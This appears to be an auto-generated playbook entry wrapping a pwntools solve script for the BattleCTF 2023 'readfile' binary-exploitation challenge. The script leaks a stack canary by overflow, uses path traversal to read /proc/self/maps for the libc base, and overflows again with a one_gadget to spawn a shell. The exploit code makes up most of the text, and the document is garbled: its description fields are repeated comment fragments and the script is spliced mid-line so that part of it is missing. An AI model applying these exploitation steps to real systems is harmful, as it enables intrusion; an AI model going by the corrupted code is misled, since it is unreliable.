# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFE57A26B73CE727`
> Repository: 0xbugpwn/battleCTF-2023
> Original path: Prequal/Pwn/readfile/solution/solve.py
> Source: https://github.com/0xbugpwn/battleCTF-2023/blob/9d70fd903f14ab4a32e3cf4852dc5638cfb2d164/Prequal/Pwn/readfile/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** BattleCTF 2023
**Difficulty:** 

## Description

!/usr/bin/python3 ########################### ## Stage 1: Leak canary ### ########################### #############################################

## Concept

!/usr/bin/python3 ########################### ## Stage 1: Leak canary ### ########################### #############################################

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation
- Python

## Tools

python, pwntools, checksec

## Phases

### analysis: Review the documented script

!/usr/bin/python3 ########################### ## Stage 1: Leak canary ### ########################### #############################################

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/python3

from pwn import *

exe = ELF('readfile', checksec=False)
libc = ELF('libc.so.6', checksec=False)
context.binary = exe

info = lambda msg: log.info(msg)
sla = lambda msg, data: p.sendlineafter(msg, data)
sa = lambda msg, data: p.sendafter(msg, data)
sl = lambda data: p.sendline(data)
s = lambda data: p.send(data)

if args.LOCAL:
	p = process(exe.path)
else:
	p = remote('pwn.battlectf.online', 1000)

############################
### Stage 1: Leak canary ###
############################
sa(b'name: ', b'A'*0x29)
sla(b'> ', b'1')
sa(b'name: ', b'A'*0x30)
p.recvuntil(b'A'*0x58)
canary = (u64(p.recv(8)) >> 8)  ', b'1')
sa(b'name: ', b'../../../' + b'./'*12 + b'proc/self/maps')
output = p.recvuntil(b'libc.so.6').split(b'\n')[-1]
libc.address = int(output[:output.index(b'-')], 16)
info("Libc base: " + hex(libc.address))

##########################################
### Stage 3: Get shell with one_gadget ###
##########################################
sla(b'> ', b'2')
payload = flat(
	b'A'*0x28,
	canary,
	0,
	libc.address + 0x50a37
	)
sla(b'feedback: ', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `0xbugpwn/battleCTF-2023`
- Path: `Prequal/Pwn/readfile/solution/solve.py`
- Commit: `9d70fd903f14ab4a32e3cf4852dc5638cfb2d164`
- URL: https://github.com/0xbugpwn/battleCTF-2023/blob/9d70fd903f14ab4a32e3cf4852dc5638cfb2d164/Prequal/Pwn/readfile/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
